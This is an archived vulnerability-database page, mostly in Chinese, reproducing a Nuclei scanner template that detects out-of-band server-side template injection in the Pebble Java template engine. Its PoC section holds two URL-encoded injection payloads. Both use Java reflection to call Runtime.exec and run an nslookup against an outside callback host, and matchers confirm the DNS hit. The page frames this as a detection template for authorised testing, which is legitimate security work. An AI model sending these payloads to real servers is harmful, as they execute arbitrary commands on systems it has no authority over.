---
title: 'pebble-oob: Pebble - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Pebble
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/pebble-oob.yaml
biupoc_url: https://poc.biu.life/ti/pI_ZumhUMBOhImKUSXdpOtqaU-uwpOU9Cpt_fMlX3wjxuIkd-qJkso8lXq7E2jPPQdgQQjshnpsrdLIfQpHFHQBWNP3jTZw
references:
- https://s4e.io/tools/pebble-out-of-band-template-injection-ssti-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://techbrunch.github.io/patt-mkdocs/Server%20Side%20Template%20Injection/
- https://securitylab.github.com/advisories/GHSL-2020-050-pebble/
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-java-pebble
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://portswigger.net/web-security/server-side-template-injection
---

# pebble-oob: Pebble - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pI_ZumhUMBOhImKUSXdpOtqaU-uwpOU9Cpt_fMlX3wjxuIkd-qJkso8lXq7E2jPPQdgQQjshnpsrdLIfQpHFHQBWNP3jTZw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Pebble
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Pebble is a Java templating engine inspired by Twig and similar to the Python Jinja Template Engine syntax. It features templates inheritance and easy-to-read syntax, ships with built-in autoescaping for security, and includes integrated support for internationalization.

## PoC

```yaml
id: pebble-oob

info:
  name: Pebble - Out of Band Template Injection
  author: ritikchaddha
  severity: high
  description: |
    Pebble is a Java templating engine inspired by Twig and similar to the Python Jinja Template Engine syntax. It features templates inheritance and easy-to-read syntax, ships with built-in autoescaping for security, and includes integrated support for internationalization.
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#pebble---code-execution
  metadata:
    max-request: 1
  tags: ssti,dast,pebble,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "{%25%20set%20cmd%20=%20%27nslookup%20-type=SRV%20{{interactsh-url}}%27%20%25}{%25%20set%20bytes%20%3D%20(1).TYPE.forName(%27java.lang.Runtime%27).methods%5B6%5D.invoke(null,null).exec(cmd).inputStream.readAllBytes()%20%25}{{%20(1).TYPE.forName(%27java.lang.String%27).constructors%5B0%5D.newInstance((%5Bbytes%5D).toArray())%20}}"
        - "{{%20variable.getClass().forName(%27java.lang.Runtime%27).getRuntime().exec(%27nslookup%20-type=SRV%20{{interactsh-url}}%27)%20}}"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    skip-variables-check: true
    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4a0a0047304502202973ce41aba5444756d121a20dabe25b8d0f799b32f9961010f5c1e70a68cd3a022100caee28c8c1510c25bc56b2b29702dfe80b13e4f9507c510616c9a2deed75440c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pebble-oob-pebble-out-of-band-template-injection.yaml`](../../pocs/2025/2025_pebble-oob-pebble-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/pebble-oob.yaml
- https://s4e.io/tools/pebble-out-of-band-template-injection-ssti-scanner
- https://nuclei-templates.com/vulnerability/dast/
- https://techbrunch.github.io/patt-mkdocs/Server%20Side%20Template%20Injection/
- https://securitylab.github.com/advisories/GHSL-2020-050-pebble/
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/code-execution-via-ssti-java-pebble
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
- https://portswigger.net/web-security/server-side-template-injection
